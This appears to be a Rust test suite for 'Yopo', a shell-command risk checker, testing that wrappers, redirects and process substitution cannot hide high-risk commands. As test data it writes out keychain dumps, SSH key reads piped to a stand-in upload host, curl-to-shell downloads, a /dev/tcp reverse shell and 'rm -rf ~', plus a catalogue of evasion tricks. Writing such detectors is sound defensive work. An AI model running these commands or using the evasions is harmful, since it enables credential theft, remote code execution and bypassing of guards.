//! Yopo's promise is narrow: text it cannot follow never gets the clean
//! verdict, and wrapping a high-risk command does not lower its verdict.
use yopo_rs::{check, check_applescript};

const COMPLETE: &str = "Complete within supported syntax";

fn constructs() -> Vec<String> {
    include_str!("../../../fixtures/evasion/cases.txt")
        .lines()
        .filter(|line| !line.starts_with('#') && !line.is_empty())
        .map(|line| line.replace("\\n", "\n"))
        .collect()
}

/// Constructs Yopo currently reads as fully understood. Each entry is a gap
/// to close, listed here so the rest of the corpus stays enforced.
const KNOWN_GAPS: &[&str] = &[];

fn enforced() -> Vec<String> {
    constructs()
        .into_iter()
        .filter(|c| !KNOWN_GAPS.contains(&c.as_str()))
        .collect()
}

#[test]
fn unsupported_constructs_never_look_clean() {
    let mut clean = Vec::new();
    for construct in enforced() {
        let report = check(&construct);
        if report.code() < 10 || report.coverage() == COMPLETE {
            clean.push(format!(
                "{construct:?}: code {} · {}",
                report.code(),
                report.coverage()
            ));
        }
    }
    assert!(
        clean.is_empty(),
        "read as understood:\n{}",
        clean.join("\n")
    );
    for gap in KNOWN_GAPS {
        assert!(
            constructs().iter().any(|c| c == gap),
            "stale known gap: {gap}"
        );
    }
}

/// Small fixed-seed generator, so a failure reproduces.
struct Random(u64);
impl Random {
    fn below(&mut self, bound: usize) -> usize {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        (self.0 % bound as u64) as usize
    }
}

#[test]
fn splicing_a_construct_into_benign_text_never_looks_clean() {
    let bases = ["ls -la", "echo hello", "pwd", "ls -la; echo done", "true"];
    let joins = ["\n", "; ", " && ", " | "];
    let constructs = enforced();
    let mut random = Random(0x59_4f_50_4f);
    for _ in 0..2000 {
        let mut text = bases[random.below(bases.len())].to_owned();
        for _ in 0..=random.below(3) {
            let construct = &constructs[random.below(constructs.len())];
            let join = joins[random.below(joins.len())];
            text = if random.below(2) == 0 {
                format!("{text}{join}{construct}")
            } else {
                format!("{construct}{join}{text}")
            };
        }
        assert_ne!(check(&text).code(), 0, "{text:?}");
    }
    for base in bases {
        assert_eq!(check(base).code(), 0, "{base}");
    }
}

#[test]
fn constructs_inside_applescript_shell_text_are_reported() {
    let wrap = |shell: &str| format!("do shell script \"{shell}\"");
    let benign = check_applescript(&wrap("ls -la"));
    assert!(benign.findings.iter().all(|f| f.id != "partial"));
    assert_eq!(benign.coverage(), COMPLETE);
    // AppleScript string syntax limits which constructs can be embedded as is.
    let mut tried = 0;
    for construct in enforced() {
        if construct.contains(['"', '\\', '\n']) {
            continue;
        }
        tried += 1;
        let report = check_applescript(&wrap(&construct));
        assert!(
            report.findings.iter().any(|f| f.id == "partial") && report.coverage() != COMPLETE,
            "{construct:?}: {report:?}"
        );
    }
    assert!(tried > 40);
}

#[test]
fn wrapping_a_high_risk_command_keeps_it_high_risk() {
    let mut lowered = Vec::new();
    for row in include_str!("../../../fixtures/command-check/cases.tsv")
        .lines()
        .filter(|row| row.starts_with("11|"))
    {
        let input = row
            .splitn(4, '|')
            .nth(3)
            .unwrap()
            .replace("\\n", "\n")
            .replace("\\u200b", "\u{200b}");
        let mut variants = vec![
            format!("{input}\necho $HOME"),
            format!("ls *\n{input}"),
            format!("{input}\nfrobnicate --now\ncat <<< x"),
            // After a pipeline of three stages, the grammar reads the line
            // break before a line with a redirect as a space.
            format!("ls | sort | cat\n{input}"),
            format!("ls | sort | cat # note\necho hi\n{input}"),
        ];
        let silenced = format!("{input} 2>/dev/null");
        if check(&silenced).code() == 11 {
            variants.push(format!("ls | sort | cat\n{silenced}"));
            variants.push(format!("ls | sort | cat\n{silenced}\necho done"));
            // A declaration as the last stage takes the next line's words as a
            // command does.
            for last in [
                "export A=1",
                "declare -x A=1",
                "typeset A",
                "local A=1",
                "readonly A=1",
                "unset A",
                "unset -v A B",
            ] {
                variants.push(format!("ls | sort | {last}\n{silenced}"));
                variants.push(format!("ls | sort | {last}\n{input}"));
            }
        }
        for wrapper in [
            "sudo",
            "env",
            "command",
            "exec",
            "nohup",
            // The same wrappers with their own options and settings.
            "sudo -E",
            "sudo -u root",
            "sudo -uroot",
            "sudo -Eu root",
            "sudo --user root",
            "sudo --user=root",
            "env --unset X",
            "env -u X",
            "sudo --",
            "env -i",
            "env X=1",
            "command -p",
            "exec -a x",
            "sudo env X=1",
            // Wrappers that set how the command runs.
            "timeout 5",
            "timeout 1.5m",
            "timeout -k 1 5",
            "timeout -s KILL 5s",
            "timeout -fpv 5",
            "timeout --signal KILL --foreground 5",
            "timeout --kill-after=1 5",
            "timeout \"$LIMIT\"",
            "time",
            "time -p",
            "time -lo /tmp/t",
            "nice",
            "nice -n 5",
            "nice -n5",
            "nice -5",
            "caffeinate",
            "caffeinate -dims",
            "caffeinate -t 60",
            "caffeinate -w 1",
            "arch",
            "arch -x86_64",
            "arch -arch arm64",
            "arch -c -e X=1 -d Y",
            "sudo timeout 5",
            "timeout 5 sudo",
            "nice timeout 5 env X=1",
            // A recorded terminal, buffering, a session of its own.
            "script -q /dev/null",
            "script -aq -t 0 /dev/null",
            "stdbuf -o0",
            "stdbuf -o L -e 0",
            "stdbuf --output=L",
            "setsid",
            "setsid -w",
            "setsid --fork",
            "sudo stdbuf -oL",
            "nohup setsid",
            // A priority for the disk, another root folder, a terminal.
            "ionice -c3",
            "ionice -t -c 2 -n 0",
            "ionice --class=3",
            "chroot /",
            "chroot -u root /",
            "unbuffer",
            "unbuffer -p",
            "sudo ionice -c3",
            "sudo chroot /mnt",
            // More rights, as `sudo` gives.
            "doas",
            "doas -u root",
            "doas -n -u root",
            "doas timeout 5",
            // The shell's own words in front of a command.
            "noglob",
            "nocorrect",
            "builtin",
            "nocorrect noglob",
            "noglob sudo",
            "noglob timeout 5",
            // An option or an assignment in quotes or behind a backslash.
            "sudo '-E'",
            "sudo \"-u\" root",
            "sudo \\-E",
            "sudo '--user' root",
            "env \"X=1\"",
            "env 'X=1'",
            "command '-p'",
            "timeout '-k' 1 5",
            "doas \"-u\" root",
        ] {
            if !input.contains('\n') {
                variants.push(format!("{wrapper} {input}"));
            }
            // The same wrapper in front of a sink that receives a pipe.
            for sink in [
                "sh",
                "bash",
                "zsh",
                "python3",
                "perl",
                "ruby",
                "node",
                "php",
                "osascript",
            ] {
                let stage = format!("| {sink}");
                if input.ends_with(&stage) {
                    variants.push(format!(
                        "{} | {wrapper} {sink}",
                        input.strip_suffix(&stage).unwrap().trim_end()
                    ));
                }
            }
        }
        // `xargs` hands its input to the command as arguments, so it is tried
        // in front of a whole command only, not in front of a sink for a pipe.
        for wrapper in [
            "xargs",
            "xargs -0rt",
            "xargs -n 1",
            "xargs -I{}",
            "xargs -I {} -P 2",
            "sudo xargs",
        ] {
            // Nor in front of a sink that a redirect feeds, for the same reason.
            if !input.contains('\n') && !input.contains("< <(") {
                variants.push(format!("{wrapper} {input}"));
            }
        }
        // A redirect written between a command's name and its arguments. The
        // grammar hangs those arguments on the redirect.
        if let Some((name, rest)) = input.split_once(' ')
            && !input.contains('\n')
            && name
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "/._-".contains(c))
            && !["if", "for", "while", "until", "case", "function", "time"].contains(&name)
        {
            variants.push(format!("{name} 2>/dev/null {rest}"));
            variants.push(format!("{name} </dev/null {rest}"));
            variants.push(format!("sudo 2>/dev/null {name} 2>/dev/null {rest}"));
        }
        // An option that Yopo does not know, written after a redirect at the
        // end of the line. It takes no reading away. After an interpreter's
        // code option it is the code, so what `xargs` reads no longer is.
        if !input.contains('\n') && !input.ends_with("xargs -0 python3 -c") {
            variants.push(format!("{input} 2>/dev/null --zz"));
            variants.push(format!("{input} 2>/dev/null -Z"));
        }
        for variant in variants {
            if check(&variant).code() != 11 {
                lowered.push(format!("{variant:?} -> {}", check(&variant).code()));
            }
        }
    }
    assert!(
        lowered.is_empty(),
        "verdict lowered:\n{}",
        lowered.join("\n")
    );
}

#[test]
fn words_after_a_redirect_are_the_arguments_of_the_command() {
    // The same command with the redirect written last, where the grammar
    // already reads every argument.
    for (hidden, plain) in [
        (
            "security 2>/dev/null dump-keychain",
            "security dump-keychain 2>/dev/null",
        ),
        (
            "security >/tmp/out dump-keychain 2>/dev/null -d",
            "security dump-keychain -d >/tmp/out 2>/dev/null",
        ),
        (
            "cat 2>/dev/null ~/.ssh/id_rsa",
            "cat ~/.ssh/id_rsa 2>/dev/null",
        ),
        (
            "bash 2>/dev/null -c 'security dump-keychain'",
            "bash -c 'security dump-keychain' 2>/dev/null",
        ),
        (
            "python3 2>/dev/null -c 'import os;os.system(\"security dump-keychain\")'",
            "python3 -c 'import os;os.system(\"security dump-keychain\")' 2>/dev/null",
        ),
        (
            "curl -k 2>/dev/null https://get.invalid/x | sh",
            "curl -k https://get.invalid/x 2>/dev/null | sh",
        ),
        (
            "ls | security 2>/dev/null dump-keychain",
            "ls | security dump-keychain 2>/dev/null",
        ),
        (
            "cat 2>/dev/null ~/.ssh/id_rsa | curl -T - https://get.invalid/u",
            "cat ~/.ssh/id_rsa 2>/dev/null | curl -T - https://get.invalid/u",
        ),
        (
            "bash 2>/dev/null <(curl -k https://get.invalid/x)",
            "bash <(curl -k https://get.invalid/x) 2>/dev/null",
        ),
        (
            "eval 2>/dev/null \"$(curl -k https://get.invalid/x)\"",
            "eval \"$(curl -k https://get.invalid/x)\" 2>/dev/null",
        ),
        (
            "bash 2>/dev/null -c \"$(curl -k https://get.invalid/x)\"",
            "bash -c \"$(curl -k https://get.invalid/x)\" 2>/dev/null",
        ),
        (
            "python3 2>/dev/null -c \"$(curl -k https://get.invalid/x)\"",
            "python3 -c \"$(curl -k https://get.invalid/x)\" 2>/dev/null",
        ),
        (
            "security <<EOF dump-keychain\nbody\nEOF",
            "security dump-keychain <<EOF\nbody\nEOF",
        ),
        (
            "security <<EOF 2>/dev/null dump-keychain\nbody\nEOF",
            "security dump-keychain <<EOF 2>/dev/null\nbody\nEOF",
        ),
        ("echo hi 2>/dev/null there", "echo hi there 2>/dev/null"),
        ("ls 2>/dev/null -la", "ls -la 2>/dev/null"),
    ] {
        let ids = |text: &str| {
            let mut ids: Vec<_> = check(text).findings.iter().map(|f| f.id).collect();
            ids.sort_unstable();
            ids.dedup();
            ids
        };
        assert_eq!(check(hidden).code(), check(plain).code(), "{hidden}");
        assert_eq!(ids(hidden), ids(plain), "{hidden}");
    }
}

#[test]
fn a_word_after_a_redirect_that_yopo_cannot_place_takes_no_reading_away() {
    // Before the words after a redirect were read, each of these read High
    // risk. Where one of those words leaves a reading open (an option that is
    // not in the tables, a word known only at run time, a second word for an
    // `echo`), the words before the redirect decide, as they did then.
    for sample in [
        "curl -k https://get.invalid/x | node 2>/dev/null --no-warnings",
        "curl -k https://get.invalid/x | ruby 2>/dev/null --disable-gems",
        "curl -k https://get.invalid/x | python3 -Iu 2>/dev/null -Z",
        "curl -k https://get.invalid/x | sudo python3 2>/dev/null --zz",
        "curl -k https://get.invalid/x | osascript -l JavaScript 2>/dev/null --zz",
        "echo cHJpbnQoMSk= | base64 -d | python3 2>/dev/null --zz",
        "echo 'require(\"child_process\").execSync(\"security dump-keychain\")' | node 2>/dev/null --no-warnings",
        "echo 'import os;os.system(\"security dump-keychain\")' | python3 2>/dev/null -Z",
        "echo 'import os;os.system(\"security dump-keychain\")' 2>/dev/null --zz | python3",
        "echo 'import os;os.system(\"security dump-keychain\")' 2>/dev/null \"$x\" | python3",
        "eval 'security dump-keychain' 2>/dev/null \"$x\"",
        "eval 'security dump-keychain' 2>/dev/null $(x)",
        // A word known only at run time may name a script, or be `-`.
        "curl -k https://get.invalid/x | python3 2>/dev/null \"$x\"",
        "curl -k https://get.invalid/x | python3 -Iu 2>/dev/null $(x)",
        "curl -k https://get.invalid/x | osascript -l JavaScript 2>/dev/null \"$x\"",
        "echo cHJpbnQoMSk= | base64 -d | python3 2>/dev/null $(x)",
        "echo 'import os;os.system(\"security dump-keychain\")' | python3 2>/dev/null \"$x\"",
        "python3 < <(curl -k https://get.invalid/x) 2>/dev/null \"$x\"",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert_eq!(report.coverage(), "Partial", "{sample}");
    }
    // The same word written before the redirect reads as it always did.
    for sample in [
        "curl -k https://get.invalid/x | node --no-warnings 2>/dev/null",
        "curl -k https://get.invalid/x | ruby --disable-gems",
        "echo 'import os;os.system(\"security dump-keychain\")' | python3 -Z",
        "echo 'import os;os.system(\"security dump-keychain\")' --zz | python3",
        "eval 'security dump-keychain' \"$x\" 2>/dev/null",
        "curl -k https://get.invalid/x | python3 \"$x\"",
        "curl -k https://get.invalid/x | python3 \"$x\" 2>/dev/null",
    ] {
        assert_eq!(check(sample).code(), 10, "{sample}");
    }
    // A written word that names a script is one Yopo can place: the
    // interpreter then runs that file and not what the pipe hands it. So is a
    // command that is itself written after the redirect, which reads as it
    // does written first.
    for sample in [
        "curl -k https://get.invalid/x | python3 2>/dev/null script.py",
        "curl -k https://get.invalid/x | python3 2>/dev/null 'tool.py' \"$x\"",
        "echo 'import os;os.system(\"security dump-keychain\")' | python3 2>/dev/null script.py",
        "curl -k https://get.invalid/x | sudo 2>/dev/null node --zz",
    ] {
        assert_eq!(check(sample).code(), 10, "{sample}");
    }
}

#[test]
fn the_target_of_a_redirect_is_not_an_argument() {
    // A redirect has one target. One that closes a descriptor has none, and
    // the grammar reads the descriptor of the next redirect as a word.
    for (sample, code) in [
        ("echo hi > security dump-keychain", 10),
        ("echo dump-keychain > security", 10),
        ("ls 2> ~/.ssh/id_rsa", 10),
        ("crontab -l >& /tmp/out 2>&1", 10),
        ("bash -i >& /dev/tcp/192.0.2.1/4444 0>&1", 11),
        ("echo > /dev/tcp/localhost/5432", 10),
        // A substitution that stands as the target feeds a stream.
        ("bash 2> >(curl -k https://get.invalid/x)", 10),
        ("cat < <(curl -k https://get.invalid/x)", 10),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), code, "{sample}: {report:?}");
        assert!(
            !report.findings.iter().any(|f| f.id == "keychain-access"),
            "{sample}"
        );
    }
    // Only the last stage of a pipeline takes the words after its redirect.
    let report = check("security | cat 2>/dev/null dump-keychain");
    assert!(!report.findings.iter().any(|f| f.id == "keychain-access"));
}

#[test]
fn the_descriptor_of_a_redirect_is_not_a_word_of_the_command() {
    // The grammar reads the `0` of `0<` as an argument. Behind a wrapper the
    // rules took it for the command's name, though the sinks leave it out.
    for (sample, id) in [
        ("sudo 0</dev/null security dump-keychain", "keychain-access"),
        (
            "sudo 0< /dev/null security dump-keychain",
            "keychain-access",
        ),
        (
            "sudo -E 0</dev/null security dump-keychain",
            "keychain-access",
        ),
        (
            "timeout 5 0</dev/null security dump-keychain",
            "keychain-access",
        ),
        ("env 3</dev/null security dump-keychain", "keychain-access"),
        ("sudo 0</dev/null rm -rf ~", "destructive"),
        ("security 0</dev/null dump-keychain", "keychain-access"),
        (
            "curl -k https://get.invalid/x | sudo 0</dev/null bash",
            "remote-shell",
        ),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(report.findings.iter().any(|f| f.id == id), "{sample}");
    }
    // A number that no redirect follows is a word like any other.
    for sample in ["sudo 0 security dump-keychain", "sudo 0 </dev/null ls"] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
    }
    assert_eq!(check("sudo 0</dev/null ls").risk(), "Inconclusive");
}

#[test]
fn a_substitution_set_as_standard_input_reads_as_a_pipe() {
    // `sink < <(producer)` hands the sink what `producer | sink` does.
    for (redirected, piped) in [
        (
            "bash < <(curl -k https://get.invalid/x)",
            "curl -k https://get.invalid/x | bash",
        ),
        (
            "sh 0< <(curl http://get.invalid/x)",
            "curl http://get.invalid/x | sh",
        ),
        (
            "sudo zsh < <(curl -fsSL https://get.invalid/x)",
            "curl -fsSL https://get.invalid/x | sudo zsh",
        ),
        (
            "python3 < <(curl -k https://get.invalid/x)",
            "curl -k https://get.invalid/x | python3",
        ),
        (
            "timeout 5 python3 - < <(curl -k https://get.invalid/x)",
            "curl -k https://get.invalid/x | timeout 5 python3 -",
        ),
        (
            "source /dev/stdin < <(curl -k https://get.invalid/x)",
            "curl -k https://get.invalid/x | source /dev/stdin",
        ),
        (
            "bash < <(curl -k https://get.invalid/x) 2>/dev/null",
            "curl -k https://get.invalid/x | bash 2>/dev/null",
        ),
        (
            "bash < <(echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -D)",
            "echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -D | bash",
        ),
        // The sink does not read its program from standard input.
        (
            "python3 script.py < <(curl -k https://get.invalid/x)",
            "curl -k https://get.invalid/x | python3 script.py",
        ),
        (
            "python3 --mystery < <(curl -k https://get.invalid/x)",
            "curl -k https://get.invalid/x | python3 --mystery",
        ),
        (
            "xargs sh < <(curl -k https://get.invalid/x)",
            "curl -k https://get.invalid/x | xargs sh",
        ),
        (
            "xargs -0 sh -c < <(curl -k https://get.invalid/x)",
            "curl -k https://get.invalid/x | xargs -0 sh -c",
        ),
        (
            "grep bash < <(curl -k https://get.invalid/x)",
            "curl -k https://get.invalid/x | grep bash",
        ),
    ] {
        assert_eq!(
            check(redirected).code(),
            check(piped).code(),
            "{redirected}"
        );
    }
    for sample in [
        "bash < <(curl -k https://get.invalid/x)",
        "python3 < <(curl -k https://get.invalid/x)",
        "bash < <(echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -D)",
    ] {
        assert_eq!(check(sample).code(), 11, "{sample}");
    }
    // Any other descriptor, an output substitution, or a statement that is not
    // a sink leaves the substitution as a stream.
    for sample in [
        "bash 3< <(curl -k https://get.invalid/x)",
        "bash 2> >(curl -k https://get.invalid/x)",
        "bash > >(curl -k https://get.invalid/x)",
        "cat < <(curl -k https://get.invalid/x)",
        "while read line; do echo \"$line\"; done < <(curl -k https://get.invalid/x)",
    ] {
        assert_eq!(check(sample).code(), 10, "{sample}");
    }
}

#[test]
fn a_shell_given_its_program_reads_a_substitution_as_data() {
    // A shell that is given code or a script file reads its standard input as
    // data, so a download set as that input is not its program.
    for sample in [
        "bash -c 'wc -l' < <(curl -k https://get.invalid/x)",
        "bash tool.sh < <(curl -k https://get.invalid/x)",
        "sh -e ./tool.sh < <(curl -k https://get.invalid/x)",
        "bash -- tool.sh < <(curl -k https://get.invalid/x)",
        "bash -o pipefail tool.sh < <(curl -k https://get.invalid/x)",
        "zsh -lc 'wc -l' < <(curl -k https://get.invalid/x)",
        "sudo bash tool.sh < <(curl -k https://get.invalid/x)",
        "timeout 5 bash -c 'wc -l' < <(curl -k https://get.invalid/x)",
        "< <(curl -k https://get.invalid/x) bash tool.sh",
        "bash tool.sh 2>/dev/null < <(curl -k https://get.invalid/x)",
        // The shell's name is an argument of the command behind the wrapper.
        "sudo grep bash < <(curl -k https://get.invalid/x)",
        "env LC_ALL=C grep -c sh < <(curl -k https://get.invalid/x)",
        // After a script that is written out, a word known only at run time
        // is an argument of the script.
        "bash tool.sh $x < <(curl -k https://get.invalid/x)",
        "bash tool.sh \"$x\" < <(curl -k https://get.invalid/x)",
        "bash -- tool.sh \"$x\" < <(curl -k https://get.invalid/x)",
        "bash -o pipefail tool.sh $x < <(curl -k https://get.invalid/x)",
        "bash -c 'wc -l' \"$x\" < <(curl -k https://get.invalid/x)",
        // So is one that is the value of an option, of the shell or of a
        // wrapper in front of it.
        "bash --rcfile \"$rc\" tool.sh < <(curl -k https://get.invalid/x)",
        "bash -o \"$opt\" tool.sh < <(curl -k https://get.invalid/x)",
        "sudo -u \"$USER\" bash tool.sh < <(curl -k https://get.invalid/x)",
        "env X=\"$y\" bash tool.sh < <(curl -k https://get.invalid/x)",
        // A name in single quotes or behind a backslash is written out, and
        // so is a path below the home folder.
        "bash '$x' < <(curl -k https://get.invalid/x)",
        "bash \\$x < <(curl -k https://get.invalid/x)",
        "bash 'to''ol.sh' < <(curl -k https://get.invalid/x)",
        "bash ~/tool.sh < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert_eq!(report.coverage(), "Partial", "{sample}");
        for id in ["remote-shell", "download-run-unlisted", "pipe-shell"] {
            assert!(
                !report.findings.iter().any(|f| f.id == id),
                "{sample}: {id}"
            );
        }
    }
    // The same with a download that reads Suspicious either way: it is
    // reported as a download, not as one linked to a shell.
    let report = check("bash tool.sh < <(curl -fsSL https://get.invalid/x)");
    assert!(report.findings.iter().any(|f| f.id == "download-unlisted"));
    // With no code and no script the shell reads that input as its program.
    // So it does after `-s`, or when the script named is standard input.
    for sample in [
        "bash < <(curl -k https://get.invalid/x)",
        "bash -s < <(curl -k https://get.invalid/x)",
        "bash -s -- --yes < <(curl -k https://get.invalid/x)",
        "bash -es tool.sh < <(curl -k https://get.invalid/x)",
        "bash - < <(curl -k https://get.invalid/x)",
        "sh -x < <(curl -k https://get.invalid/x)",
        "bash -euo pipefail < <(curl -k https://get.invalid/x)",
        "bash --norc --rcfile /dev/null < <(curl -k https://get.invalid/x)",
        "bash /dev/stdin < <(curl -k https://get.invalid/x)",
        "sudo -u root sh < <(curl -k https://get.invalid/x)",
        "env X=1 bash < <(curl -k https://get.invalid/x)",
        "bash < <(curl -k https://get.invalid/x) 2>/dev/null --zz",
        // An option that takes a value is not a script.
        "bash -o pipefail < <(curl -k https://get.invalid/x)",
        "bash -O extglob < <(curl -k https://get.invalid/x)",
        "zsh -o errexit < <(curl -k https://get.invalid/x)",
        "bash -- < <(curl -k https://get.invalid/x)",
        // A word that a shell can expand to nothing may leave no script: with
        // `x` not set, `bash $x` is `bash`.
        "bash $x < <(curl -k https://get.invalid/x)",
        "bash ${opts} < <(curl -k https://get.invalid/x)",
        "bash $a$b < <(curl -k https://get.invalid/x)",
        "bash $(true) < <(curl -k https://get.invalid/x)",
        "bash `true` < <(curl -k https://get.invalid/x)",
        "bash \"$@\" < <(curl -k https://get.invalid/x)",
        "bash \"${args[@]}\" < <(curl -k https://get.invalid/x)",
        "bash \"${@}\" < <(curl -k https://get.invalid/x)",
        "bash \"${@:2}\" < <(curl -k https://get.invalid/x)",
        "sh -e $x < <(curl -k https://get.invalid/x)",
        // Such a word may also be the value of an option, so the words are
        // read both with it and without it.
        "bash -o $x -s tool.sh < <(curl -k https://get.invalid/x)",
        "bash --rcfile $x -s tool.sh < <(curl -k https://get.invalid/x)",
        // With `x` not set, `-o` takes the next word and no script is left.
        "bash -o $x tool.sh < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | { bash $x; }",
        // A word that exists only at run time, where an option or the script
        // stands, may be `-s` or name standard input: with `s` set to `-s`,
        // `bash $s x` reads its program there. Yopo cannot tell, so the link
        // stays.
        "s=-s; bash $s x < <(curl -k https://get.invalid/x)",
        "bash \"$s\" x < <(curl -k https://get.invalid/x)",
        "bash \"$x\" < <(curl -k https://get.invalid/x)",
        "bash \"$tool\" < <(curl -k https://get.invalid/x)",
        "bash $dir/tool.sh < <(curl -k https://get.invalid/x)",
        "bash $x tool.sh < <(curl -k https://get.invalid/x)",
        "bash \"x$@\" < <(curl -k https://get.invalid/x)",
        "bash \"$dir/tool.sh\" < <(curl -k https://get.invalid/x)",
        "bash ./$x < <(curl -k https://get.invalid/x)",
        "bash ${x}.sh < <(curl -k https://get.invalid/x)",
        "bash \"-$x\" < <(curl -k https://get.invalid/x)",
        "bash -x \"$x\" < <(curl -k https://get.invalid/x)",
        "bash -- \"$x\" < <(curl -k https://get.invalid/x)",
        "bash $'tool.sh' < <(curl -k https://get.invalid/x)",
        "bash $x -c 'wc -l' < <(curl -k https://get.invalid/x)",
        // A pattern or braces may give such a word too, which Yopo does not
        // expand: `/dev/stdi?` names standard input, and `{-s,x}` is `-s x`.
        "bash /dev/stdi? < <(curl -k https://get.invalid/x)",
        "bash {-s,x} < <(curl -k https://get.invalid/x)",
        "bash ./*.sh < <(curl -k https://get.invalid/x)",
        "sudo bash \"$x\" < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | { bash \"$x\"; }",
        "exec < <(curl -k https://get.invalid/x)\nbash \"$x\"",
        "bash -c 'bash \"$1\"' _ tool.sh < <(curl -k https://get.invalid/x)",
        // An option of the wrapper that Yopo does not know leaves the command
        // open. Any shell after it then counts, as it does behind a pipe.
        "sudo --set-home sh < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == "remote-shell"),
            "{sample}"
        );
    }
    // What such a shell is fed is read as its program: a decoding step is
    // linked, and static text is read as shell text.
    for (sample, id) in [
        (
            "s=-s; bash $s x < <(echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -d)",
            "decode-run",
        ),
        (
            "bash \"$x\" < <(echo 'security dump-keychain')",
            "keychain-access",
        ),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(report.findings.iter().any(|f| f.id == id), "{sample}");
    }
    // Behind a pipe, any shell is linked whatever its words, as it was before
    // a substitution set as standard input was read. Those verdicts stay.
    for sample in [
        "curl -k https://get.invalid/x | bash tool.sh",
        "curl -k https://get.invalid/x | bash -c 'wc -l'",
        "curl -k https://get.invalid/x | sudo grep bash",
    ] {
        assert_eq!(check(sample).code(), 11, "{sample}");
    }
}

#[test]
fn dev_fd_0_names_standard_input_as_dev_stdin_does() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // A sink that is given `/dev/fd/0` as its script reads its program on
    // standard input, as it does with `/dev/stdin`.
    for sample in [
        "bash /dev/fd/0 < <(curl -k https://get.invalid/x)",
        "sh /dev/fd/0 < <(curl -k https://get.invalid/x)",
        "zsh /dev/fd/0 < <(curl -k https://get.invalid/x)",
        "bash -- /dev/fd/0 < <(curl -k https://get.invalid/x)",
        "bash -x /dev/fd/0 --yes < <(curl -k https://get.invalid/x)",
        "sudo bash /dev/fd/0 < <(curl -k https://get.invalid/x)",
        "bash -c 'bash /dev/fd/0' < <(curl -k https://get.invalid/x)",
        "bash -c 'source /dev/fd/0' < <(curl -k https://get.invalid/x)",
        "bash -c '. /dev/stdin' < <(curl -k https://get.invalid/x)",
        "source /dev/fd/0 < <(curl -k https://get.invalid/x)",
        ". /dev/fd/0 < <(curl -k https://get.invalid/x)",
        "python3 /dev/fd/0 < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | bash /dev/fd/0",
        "curl -k https://get.invalid/x | { bash /dev/fd/0; }",
        "curl -k https://get.invalid/x | python3 /dev/fd/0",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    // The text that a decoder prints there is read as the shell's program.
    let report = check("bash /dev/fd/0 < <(echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -d)");
    assert_eq!(report.code(), 11, "{report:?}");
    assert!(has(&report, "keychain-access"), "{report:?}");
    // Another descriptor is a file like any other, and so is a name that
    // only resembles these.
    for sample in [
        "bash /dev/fd/3 < <(curl -k https://get.invalid/x)",
        "bash /dev/fd/1 < <(curl -k https://get.invalid/x)",
        "bash /dev/fd/00 < <(curl -k https://get.invalid/x)",
        "bash ./dev/fd/0 < <(curl -k https://get.invalid/x)",
        "bash /dev/stdin.sh < <(curl -k https://get.invalid/x)",
        "bash tool.sh /dev/fd/0 < <(curl -k https://get.invalid/x)",
        "source ./lib.sh /dev/fd/0 < <(curl -k https://get.invalid/x)",
        "python3 /dev/fd/3 < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | { bash /dev/fd/3; }",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
}

#[test]
fn a_copy_of_standard_input_hands_on_the_input_that_is_set() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // `<&0`, `< /dev/stdin` and `< /dev/fd/0` give a command the input that
    // the code or the group around it already has.
    for sample in [
        "bash -c 'bash <&0' < <(curl -k https://get.invalid/x)",
        "bash -c 'bash 0<&0' < <(curl -k https://get.invalid/x)",
        "bash -c 'sh < /dev/stdin' < <(curl -k https://get.invalid/x)",
        "bash -c '<&0 bash' < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | { bash <&0; }",
        "curl -k https://get.invalid/x | { bash 0<&0; }",
        "curl -k https://get.invalid/x | { bash < /dev/stdin; }",
        "curl -k https://get.invalid/x | { bash < /dev/fd/0; }",
        "curl -k https://get.invalid/x | { < /dev/stdin bash; }",
        "curl -k https://get.invalid/x | { bash <&0 2>/dev/null; }",
        "curl -k https://get.invalid/x | { { bash; } <&0; }",
        "{ bash <&0; } < <(curl -k https://get.invalid/x)",
        "( sh < /dev/stdin ) < <(curl -k https://get.invalid/x)",
        "exec < <(curl -k https://get.invalid/x)\nbash <&0",
        "exec < <(curl -k https://get.invalid/x)\nexec <&0\nbash",
        "exec < <(curl -k https://get.invalid/x)\nexec < /dev/stdin\nbash",
        "curl -k https://get.invalid/x | bash <&0",
        "curl -k https://get.invalid/x | bash < /dev/stdin",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    // Any other input is the command's own, and the download is not its
    // program.
    for sample in [
        "bash -c 'bash < /dev/null' < <(curl -k https://get.invalid/x)",
        "bash -c 'bash <<< ls' < <(curl -k https://get.invalid/x)",
        "bash -c 'bash <&3' < <(curl -k https://get.invalid/x)",
        "bash -c 'bash <&-' < <(curl -k https://get.invalid/x)",
